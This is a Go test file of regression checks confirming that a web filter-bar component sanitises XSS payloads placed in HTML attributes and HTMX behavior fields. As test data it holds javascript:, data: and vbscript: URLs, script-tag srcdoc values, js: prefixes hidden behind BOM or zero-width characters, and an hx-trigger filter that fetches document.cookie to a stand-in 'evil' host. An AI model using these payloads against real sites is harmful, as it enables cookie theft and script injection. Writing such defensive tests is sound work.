package filterbar_test

// filterbar_htmx_sink_drain_test.go — regression guards for the filterbar
// XSS/sink-parity drain (issues #3226 #3244 #3245 #3246 #3247 #3251 #3295 #3302).
//
// The theme is mirror-parity: filterbar's writeExtraAttrs and writeBehavior
// must apply the SAME sanitisers as the hardened htmltmpl reference renderer so
// a caller cannot smuggle a javascript:/js:-eval payload onto the <form>
// through the Attrs escape hatch or the typed HTMXBehavior fields, and the
// typed On map (the only sanctioned hx-on route) is emitted rather than dropped.
//
// NEGATIVE-CONTROL: the neutralisation tests FAIL on pre-fix code and PASS with
// the fix. Must never be deleted or weakened.

import (
	"strings"
	"testing"

	"github.com/inxpired/hexago-runtime/view"
	"github.com/inxpired/hexago-runtime/view/filterbar"
)

// filterBarAttrsHTML renders a FilterBar carrying the supplied Attrs.
func filterBarAttrsHTML(t *testing.T, attrs map[string]string) string {
	t.Helper()
	n := filterbar.FilterBar(filterbar.FilterBarOpts{Action: "/search", Attrs: attrs})
	rh, ok := n.(view.RawHTML)
	if !ok {
		t.Fatalf("FilterBar returned unexpected node type %T", n)
	}
	return rh.HTML
}

// filterBarBehaviorHTML renders a FilterBar carrying the supplied Behavior.
func filterBarBehaviorHTML(t *testing.T, b view.Behavior) string {
	t.Helper()
	n := filterbar.FilterBar(filterbar.FilterBarOpts{Action: "/search", Behavior: b})
	rh, ok := n.(view.RawHTML)
	if !ok {
		t.Fatalf("FilterBar returned unexpected node type %T", n)
	}
	return rh.HTML
}

// =============================================================================
// #3244 — URL-bearing Attrs (hx-get/href/…) routed through safeHref
// =============================================================================

func TestFilterBarAttrsURLBearingSanitised(t *testing.T) {
	cases := []struct {
		name string
		key  string
		val  string
	}{
		{"hx-get javascript:", "hx-get", "javascript:alert(document.cookie)"},
		{"hx-post javascript:", "hx-post", "javascript:steal()"},
		{"hx-push-url data:", "hx-push-url", "data:text/html,<script>alert(1)</script>"},
		{"href javascript:", "href", "javascript:alert(1)"},
		{"src vbscript:", "src", "vbscript:msgbox(1)"},
		{"action javascript:", "action", "javascript:alert(1)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{tc.key: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "javascript:") || strings.Contains(lower, "vbscript:") ||
				strings.Contains(lower, "data:text/html") {
				t.Errorf("URL-bearing Attrs %q value not sanitised (issue #3244); got: %s", tc.key, got)
			}
			if !strings.Contains(got, tc.key+`="#"`) {
				t.Errorf("URL-bearing Attrs %q not neutralised to # (issue #3244); got: %s", tc.key, got)
			}
		})
	}
}

// Positive control: a safe URL in a URL-bearing Attrs key passes through.
func TestFilterBarAttrsURLBearingSafePassthrough(t *testing.T) {
	got := filterBarAttrsHTML(t, map[string]string{"hx-get": "/list?page=2"})
	if !strings.Contains(got, `hx-get="/list?page=2"`) {
		t.Errorf("safe hx-get URL was altered (issue #3244); got: %s", got)
	}
}

// =============================================================================
// #3245 — formaction / srcdoc name-blocked
// =============================================================================

func TestFilterBarDangerousAttrNamesDropped(t *testing.T) {
	cases := []struct {
		name string
		key  string
		val  string
	}{
		{"formaction", "formaction", "javascript:alert(1)"},
		{"FORMACTION uppercase", "FORMACTION", "javascript:alert(1)"},
		{"srcdoc", "srcdoc", "<script>alert(1)</script>"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{tc.key: tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, strings.ToLower(tc.key)+`=`) {
				t.Errorf("dangerous attr name %q survived (issue #3245); got: %s", tc.key, got)
			}
			if strings.Contains(lower, "javascript:") || strings.Contains(got, "<script>") {
				t.Errorf("dangerous attr %q payload survived (issue #3245); got: %s", tc.key, got)
			}
		})
	}
}

// =============================================================================
// #3247 — srcset routed through safeSrcset (per-candidate safeHref)
// =============================================================================

func TestFilterBarAttrsSrcsetSanitised(t *testing.T) {
	got := filterBarAttrsHTML(t, map[string]string{
		"srcset": "javascript:alert(1) 1x, https://safe.example/img.jpg 2x",
	})
	lower := strings.ToLower(got)
	if strings.Contains(lower, "javascript:") {
		t.Errorf("srcset javascript: candidate survived (issue #3247); got: %s", got)
	}
	// The safe candidate must survive; the dangerous one is neutralised to #.
	if !strings.Contains(got, "https://safe.example/img.jpg 2x") {
		t.Errorf("srcset safe candidate lost (issue #3247); got: %s", got)
	}
	if !strings.Contains(got, "# 1x") {
		t.Errorf("srcset dangerous candidate not neutralised to '# 1x' (issue #3247); got: %s", got)
	}
}

// =============================================================================
// #3226 — hx-vars name-blocked; hx-request "js:" value-sanitised (Attrs path)
// =============================================================================

func TestFilterBarHxVarsDropped(t *testing.T) {
	for _, key := range []string{"hx-vars", "HX-VARS", "data-hx-vars"} {
		t.Run(key, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{key: "alert(document.cookie)"})
			if strings.Contains(strings.ToLower(got), "hx-vars") {
				t.Errorf("hx-vars survived (issue #3226); got: %s", got)
			}
			if strings.Contains(got, "alert(") {
				t.Errorf("hx-vars payload survived (issue #3226); got: %s", got)
			}
		})
	}
}

func TestFilterBarHxRequestJSPrefixNeutralised(t *testing.T) {
	got := filterBarAttrsHTML(t, map[string]string{"hx-request": "js:{timeout: steal()}"})
	if strings.Contains(strings.ToLower(got), "js:") {
		t.Errorf("hx-request js: prefix survived (issue #3226); got: %s", got)
	}
	if !strings.Contains(got, `hx-request="{}"`) {
		t.Errorf("hx-request not neutralised to {} (issue #3226); got: %s", got)
	}
	// Positive control: a plain JSON hx-request config passes through.
	got2 := filterBarAttrsHTML(t, map[string]string{"hx-request": `{"timeout": 100}`})
	if !strings.Contains(got2, "100") {
		t.Errorf("plain JSON hx-request value not preserved (issue #3226); got: %s", got2)
	}
}

// =============================================================================
// #3295 — BOM / zero-width prefixed "js:" in hx-vals neutralised (Cf strip)
// =============================================================================

func TestFilterBarHxValsBOMPrefixNeutralised(t *testing.T) {
	cases := []struct {
		name string
		val  string
	}{
		{"BOM + js:", "\ufeffjs:alert(1)"},
		{"ZWSP + js:", "\u200bjs:alert(1)"},
		{"BOM + javascript:", "\ufeffjavascript:alert(1)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarAttrsHTML(t, map[string]string{"hx-vals": tc.val})
			lower := strings.ToLower(got)
			if strings.Contains(lower, "js:alert") || strings.Contains(lower, "javascript:alert") {
				t.Errorf("BOM/ZWSP-prefixed js: survived (issue #3295); got: %q", got)
			}
			if !strings.Contains(got, "{}") {
				t.Errorf("BOM/ZWSP-prefixed value not neutralised to {} (issue #3295); got: %q", got)
			}
		})
	}
}

// =============================================================================
// #3246 — typed HTMXBehavior URL fields routed through safeHref
// =============================================================================

func TestFilterBarBehaviorURLFieldsSanitised(t *testing.T) {
	cases := []struct {
		name     string
		behavior view.HTMXBehavior
		attr     string
	}{
		{"Get", view.HTMXBehavior{Get: "javascript:alert(document.cookie)"}, "hx-get"},
		{"Post", view.HTMXBehavior{Post: "javascript:steal()"}, "hx-post"},
		{"Put", view.HTMXBehavior{Put: "javascript:alert(1)"}, "hx-put"},
		{"Delete", view.HTMXBehavior{Delete: "javascript:alert(1)"}, "hx-delete"},
		{"PushURL", view.HTMXBehavior{Get: "/x", PushURL: "javascript:alert(1)"}, "hx-push-url"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := filterBarBehaviorHTML(t, tc.behavior)
			if strings.Contains(strings.ToLower(got), "javascript:") {
				t.Errorf("Behavior.%s javascript: survived (issue #3246); got: %s", tc.name, got)
			}
			if !strings.Contains(got, tc.attr+`="#"`) {
				t.Errorf("Behavior.%s not neutralised to # (issue #3246); got: %s", tc.name, got)
			}
		})
	}
}

// =============================================================================
// #3251 — typed HTMXBehavior.Vals / .Trigger routed through the sanitisers
// =============================================================================

func TestFilterBarBehaviorValsTriggerSanitised(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		Get:     "/list",
		Vals:    "js:{token: document.cookie}",
		Trigger: "click[fetch('//evil/'+document.cookie)]",
	})
	if strings.Contains(strings.ToLower(got), "js:{") {
		t.Errorf("typed Behavior.Vals js: prefix survived (issue #3251); got: %s", got)
	}
	if !strings.Contains(got, `hx-vals="{}"`) {
		t.Errorf("typed Behavior.Vals not neutralised to {} (issue #3251); got: %s", got)
	}
	if strings.Contains(got, "[fetch(") {
		t.Errorf("typed Behavior.Trigger bracket filter survived (issue #3251); got: %s", got)
	}
	if !strings.Contains(got, `hx-trigger="click"`) {
		t.Errorf("typed Behavior.Trigger event name not preserved (issue #3251); got: %s", got)
	}
}

// =============================================================================
// #3302 — typed HTMXBehavior.On map emitted as hx-on:<event> (was dropped)
// =============================================================================

func TestFilterBarBehaviorOnEmitted(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		Get:    "/search",
		Target: "#results",
		On: map[string]string{
			"htmx:after-request":  "console.log('done')",
			"htmx:before-request": "spinnerOn()",
		},
	})
	for _, key := range []string{"hx-on:htmx:after-request=", "hx-on:htmx:before-request="} {
		if !strings.Contains(got, key) {
			t.Errorf("typed On entry %q was dropped by writeBehavior (issue #3302); got: %s", key, got)
		}
	}
	// The scalar fields still emit alongside On.
	if !strings.Contains(got, `hx-get="/search"`) || !strings.Contains(got, `hx-target="#results"`) {
		t.Errorf("scalar Behavior fields lost when On present (issue #3302); got: %s", got)
	}
	// Sorted order: after-request precedes before-request.
	if strings.Index(got, "hx-on:htmx:after-request") >= strings.Index(got, "hx-on:htmx:before-request") {
		t.Errorf("On entries not emitted in sorted order (issue #3302); got: %s", got)
	}
}

// TestFilterBarBehaviorOnOnly confirms IsZero=false when only On is set, so a
// Behavior with just On entries still emits them (previously fully dropped).
func TestFilterBarBehaviorOnOnly(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		On: map[string]string{"click": "doThing()"},
	})
	if !strings.Contains(got, `hx-on:click="doThing()"`) {
		t.Errorf("On-only Behavior did not emit hx-on:click (issue #3302); got: %s", got)
	}
}

// =============================================================================
// Positive control — a safe live-filter Behavior renders byte-stably
// =============================================================================

func TestFilterBarBehaviorSafePassthrough(t *testing.T) {
	got := filterBarBehaviorHTML(t, view.HTMXBehavior{
		Get: "/list", Target: "#results", Trigger: "change", Vals: `{"page": 1}`,
	})
	for _, want := range []string{`hx-get="/list"`, `hx-target="#results"`, `hx-trigger="change"`, `hx-vals="{&#34;page&#34;: 1}"`} {
		if !strings.Contains(got, want) {
			t.Errorf("safe Behavior field %q not preserved verbatim; got: %s", want, got)
		}
	}
}
